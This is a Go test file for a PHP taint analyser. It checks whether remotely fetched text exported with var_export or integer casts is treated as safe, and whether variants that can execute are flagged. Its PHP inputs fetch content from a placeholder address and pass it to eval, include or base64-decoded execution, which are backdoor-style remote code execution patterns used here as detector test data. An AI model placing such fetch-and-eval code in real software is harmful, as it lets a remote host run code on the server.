package phptaint

import (
	"context"
	"reflect"
	"strings"
	"testing"
)

func analyzedResults(t *testing.T, src string) []Result {
	t.Helper()
	got := Analyze(context.Background(), []byte(src))
	if got.Status != StatusAnalyzed {
		t.Fatalf("status = %v (%s)", got.Status, got.Reason)
	}
	return got.Results
}

const remoteText = `<?php $r = file_get_contents('http://203.0.113.5/p'); `

func TestExportedValueDirectlyInCodeReportsNothing(t *testing.T) {
	for name, src := range map[string]string{
		"var_export":           `eval('return ' . var_export($r, true) . ';');`,
		"without return":       `eval(var_export($r, true) . ';');`,
		"upper case":           `eval('RETURN ' . VAR_EXPORT($r, TRUE) . ';');`,
		"fully qualified":      `eval('return ' . \var_export($r, \true) . ';');`,
		"source in the call":   `eval('return ' . var_export(file_get_contents('http://203.0.113.5/p'), true) . ';');`,
		"int cast":             `eval('return ' . (int) $r . ';');`,
		"float cast":           `eval('return ' . (float) $r . ';');`,
		"bool cast":            `eval('return ' . (bool) $r . ';');`,
		"intval":               `eval('return ' . intval($r, 16) . ';');`,
		"floatval":             `eval('return ' . floatval($r) . ';');`,
		"boolval":              `eval('return ' . boolval($r) . ';');`,
		"decoded json":         `eval('return ' . var_export(json_decode($r, true), true) . ';');`,
		"several in an array":  `eval("return ['time' => " . (int) $r . ", 'data' => array(1, " . var_export($r, true) . ")];\n");`,
		"grouping":             `eval(('return ' . (var_export($r, (true)))) . ';');`,
		"create_function":      `$f = create_function('', 'return ' . var_export($r, true) . ';');`,
		"written and included": `file_put_contents($f, '<?php return ' . var_export($r, true) . ';'); include $f;`,
		"closing tag":          `file_put_contents($f, "<?php\nreturn " . var_export($r, true) . "\n ?>\n"); include $f;`,
		"result used as data":  `file_put_contents($f, '<?php return ' . var_export($r, true) . ';'); $v = include $f; echo $v;`,
	} {
		t.Run(name, func(t *testing.T) {
			if got := analyzedResults(t, remoteText+src); len(got) != 0 {
				t.Errorf("got %+v", got)
			}
		})
	}
}

// Joomla keeps the parsed language strings in a PHP file like this.
func TestJoomlaLanguageCacheReportsNothing(t *testing.T) {
	src := `<?php
namespace Joomla\CMS\Language;

\defined('_JEXEC') or die;

class LanguageHelper
{
    public static function parseIniFile($fileName, $debug = false)
    {
        $cacheFile = JPATH_CACHE . '/language/' . md5($fileName) . '.php';

        if (is_file($cacheFile)) {
            return include $cacheFile;
        }

        $contents = file_get_contents($fileName);
        $strings  = parse_ini_string($contents, false, INI_SCANNER_RAW);
        $strings  = str_replace('\"', '"', $strings);

        file_put_contents($cacheFile, "<?php\ndefined('_JEXEC') or die;\n\nreturn " . var_export($strings, true) . ";\n");

        return include $cacheFile;
    }
}
`
	if got := analyzedResults(t, src); len(got) != 0 {
		t.Errorf("got %+v", got)
	}
	raw := strings.Replace(src, "var_export($strings, true)", "$contents", 1)
	if got := analyzedResults(t, raw); len(got) == 0 {
		t.Error("the same cache with the content written as code was not reported")
	}
}

func TestExportedValueThatCanRunIsReported(t *testing.T) {
	for name, src := range map[string]string{
		// The encoder.
		"no second argument":    `eval('return ' . var_export($r) . ';');`,
		"false":                 `eval('return ' . var_export($r, false) . ';');`,
		"number":                `eval('return ' . var_export($r, 1) . ';');`,
		"variable argument":     `eval('return ' . var_export($r, $yes) . ';');`,
		"named argument":        `eval('return ' . var_export(value: $r, return: true) . ';');`,
		"spread":                `eval('return ' . var_export(...[$r, true]) . ';');`,
		"spread first":          `eval('return ' . var_export(...$r, true) . ';');`,
		"spread second":         `eval('return ' . var_export($r, ...[true]) . ';');`,
		"method":                `eval('return ' . $o->var_export($r, true) . ';');`,
		"static method":         `eval('return ' . O::var_export($r, true) . ';');`,
		"variable function":     `$v = 'var_export'; eval('return ' . $v($r, true) . ';');`,
		"json_encode":           `eval('return ' . json_encode($r) . ';');`,
		"serialize":             `eval('return ' . serialize($r) . ';');`,
		"string cast":           `eval('return ' . (string) $r . ';');`,
		"declared var_export":   `function var_export($a, $b) { return $a; } eval('return ' . var_export($r, true) . ';');`,
		"declared intval":       `if ($x) { function intval($a) { return $a; } } eval('return ' . intval($r) . ';');`,
		"object from the bytes": `eval('return ' . var_export(unserialize($r), true) . ';');`,
		"object's own method":   `class A { static function __set_state($a) { eval($a['c']); } } $a = new A; $a->c = $r; eval('return ' . var_export($r, true) . ';');`,

		// Passed on to another function.
		"str_replace":   `eval('return ' . str_replace("'", '', var_export($r, true)) . ';');`,
		"trim":          `eval('return ' . trim(var_export($r, true), "'") . ';');`,
		"substr":        `eval(substr(var_export($r, true), 1, -1));`,
		"base64_decode": `eval(base64_decode(var_export($r, true)));`,
		"chr of ints":   `eval(chr((int) $r[0]) . chr((int) $r[1]));`,
		"offset":        `eval('return ' . var_export($r, true)[1] . ';');`,

		// The code around it.
		"single quotes":         `eval("return '" . var_export($r, true) . "';");`,
		"double quotes":         `eval('return "' . var_export($r, true) . '";');`,
		"int in quotes":         `eval("return '" . (int) $r . "';");`,
		"heredoc":               `eval("return <<<A\n" . var_export($r, true) . "\nA;\n");`,
		"line comment":          `eval('// ' . var_export($r, true) . "\n;");`,
		"block comment":         `eval('/* ' . var_export($r, true) . ' */;');`,
		"escaped quote":         `eval('return \'' . var_export($r, true) . '\';');`,
		"hex quote":             `eval("return \x27" . var_export($r, true) . "\x27;");`,
		"literal zero byte":     `eval("return [\0, " . var_export($r, true) . '];');`,
		"interpolated":          `eval("return {$q}" . var_export($r, true) . ';');`,
		"decoded by the code":   `eval('eval(base64_decode(' . var_export($r, true) . '));');`,
		"ints through chr":      `eval('eval(chr(' . (int) $r[0] . ').chr(' . (int) $r[1] . '));');`,
		"argument of a string":  `eval("return 'system'(" . var_export($r, true) . ');');`,
		"argument after space":  `eval("return 'system' (" . var_export($r, true) . ');');`,
		"function name":         `eval('return ' . var_export($r, true) . "('id');");`,
		"stored in a variable":  `eval('$x = ' . var_export($r, true) . ';'); eval($x);`,
		"stored in a constant":  `eval("define('X', " . var_export($r, true) . ');'); eval(X);`,
		"glued to a word":       `eval('return' . var_export($r, true) . ';');`,
		"glued to a value":      `eval('return ' . var_export($n, true) . var_export($r, true) . ';');`,
		"more code after":       `eval('return ' . var_export($r, true) . '; ?>' . $r);`,
		"variable run after":    `eval(var_export($r, true) . '; eval($r);');`,
		"raw text beside":       `eval('return ' . var_export($r, true) . $r . ';');`,
		"path of an include":    `include var_export($r, true) . ';';`,
		"in a variable":         `$c = 'return ' . var_export($r, true) . ';'; eval($c);`,
		"joined in steps":       `$c = "return '"; $c .= var_export($r, true); $c .= "';"; eval($c);`,
		"printed to the buffer": `ob_start(); var_export(curl_exec($c)); eval('return ' . ob_get_clean() . curl_exec($c) . ';');`,

		// Used again after it ran.
		"result executed":       `$v = eval('return ' . var_export($r, true) . ';'); eval($v);`,
		"result executed twice": `eval(eval('return ' . var_export($r, true) . ';'));`,
		"result decoded":        `$v = eval('return ' . var_export($r, true) . ';'); eval(base64_decode($v));`,
		"result returned":       `function f($r) { return eval('return ' . var_export($r, true) . ';'); } eval(f($r));`,
		"laundered then run":    `$v = var_export($r, true); eval(base64_decode($v));`,
		"int then run":          `$v = (int) $r; eval(chr($v));`,
	} {
		t.Run(name, func(t *testing.T) {
			if got := analyzedResults(t, remoteText+src); len(got) == 0 {
				t.Error("not reported")
			}
		})
	}
}

func TestExportedValueInFileThatCanRunIsReported(t *testing.T) {
	const inert = `'<?php return ' . var_export($r, true) . ';'`
	for name, src := range map[string]string{
		"no opening tag":        `file_put_contents($f, 'return ' . var_export($r, true) . ';'); include $f;`,
		"text before the tag":   `file_put_contents($f, var_export($r, true) . '<?php return 1;'); include $f;`,
		"no end":                `file_put_contents($f, '<?php return ' . var_export($r, true)); include $f;`,
		"raw text beside":       `file_put_contents($f, ` + inert + ` . $r); include $f;`,
		"in quotes":             `file_put_contents($f, "<?php return '" . var_export($r, true) . "';"); include $f;`,
		"variable in the file":  `file_put_contents($f, '<?php $x = ' . var_export($r, true) . ';'); include $f; eval($x);`,
		"appended":              `file_put_contents($f, "<?php /*"); file_put_contents($f, ` + inert + `, FILE_APPEND); include $f;`,
		"written to a handle":   `$h = fopen($f, 'a'); fwrite($h, ` + inert + `); include $f;`,
		"write filter":          `$f = 'php://filter/write=string.rot13/resource=/tmp/x'; file_put_contents($f, ` + inert + `); include $f;`,
		"own stream wrapper":    `stream_wrapper_register('x', 'W'); file_put_contents('x://a', ` + inert + `); include 'x://a';`,
		"declared writer":       `function file_put_contents($f, $d) { } file_put_contents($f, ` + inert + `); include $f;`,
		"raw text later":        `file_put_contents($f, ` + inert + `); file_put_contents($f, $r); include $f;`,
		"result executed":       `file_put_contents($f, ` + inert + `); $v = include $f; eval($v);`,
		"result executed, once": `file_put_contents($f, ` + inert + `); eval(require_once $f);`,
		"result is a path":      `file_put_contents($f, ` + inert + `); $f = include $f; include $f;`,
		"result decoded":        `file_put_contents($f, ` + inert + `); $v = (include $f)['x']; eval(gzinflate($v));`,
		"result in a loop":      `file_put_contents($f, ` + inert + `); foreach (include $f as $v) { eval($v); }`,
		"result returned":       `function f($f, $r) { file_put_contents($f, ` + inert + `); return include $f; } eval(f($f, $r));`,
		"result in a property": `class A { public $v; function a($f, $r) { file_put_contents($f, ` + inert + `); $this->v = include $f; }
			function b() { eval($this->v); } } (new A)->a($f, $r);`,
		"write inside another": `file_put_contents($g, file_put_contents($f, ` + inert + `) . $r); include $g;`,
	} {
		t.Run(name, func(t *testing.T) {
			if got := analyzedResults(t, remoteText+src); len(got) == 0 {
				t.Error("not reported")
			}
		})
	}
}

// A file is only a carrier for the include of the same path.
func TestExportedFileDoesNotTaintOtherIncludes(t *testing.T) {
	for name, src := range map[string]string{
		"other path": `file_put_contents($f, '<?php return ' . var_export($r, true) . ';'); $v = include $g; include $v;`,
		"other scope": `file_put_contents($f, '<?php return ' . var_export($r, true) . ';');
			eval((function () { return include $f; })());`,
	} {
		t.Run(name, func(t *testing.T) {
			if got := analyzedResults(t, remoteText+src); len(got) != 0 {
				t.Errorf("got %+v", got)
			}
		})
	}
}

func TestExportedFileResultLabel(t *testing.T) {
	got := analyzedResults(t, remoteText+`file_put_contents($f, '<?php return ' . var_export($r, true) . ';'); eval(include $f);`)
	if len(got) != 1 || got[0].Source != "include" || got[0].Sink != "eval" || got[0].Confidence != ConfidenceHigh {
		t.Errorf("got %+v", got)
	}
}

func TestExportedFileFallbackAgrees(t *testing.T) {
	src := []byte(remoteText + `file_put_contents($f, '<?php return ' . var_export($r, true) . ';'); $v = include $f; $w = base64_decode($v);`)
	root, _, _ := parseSource(src)
	all := collectScope(root)
	p := filePaths{root: root, tree: all.declarationTree(), calls: newResolvedCallIndex(all)}
	p.indexExports(src, all)
	got, want := taintedLocalsFallback(all, summaryTables{}), taintedLocals(all, summaryTables{})
	if want["w"].isEmpty() || !reflect.DeepEqual(got, want) {
		t.Errorf("fallback %v, solver %v", got, want)
	}
}

// Many values and long text must not cost more than their length.
func TestExportedValueLongCode(t *testing.T) {
	src := remoteText + `eval('return [' . ` + strings.Repeat(`(int) $r . ', ' . `, 50_000) + `var_export($r, true) . '];');`
	if got := analyzedResults(t, src); len(got) != 0 {
		t.Errorf("got %+v", got)
	}
}
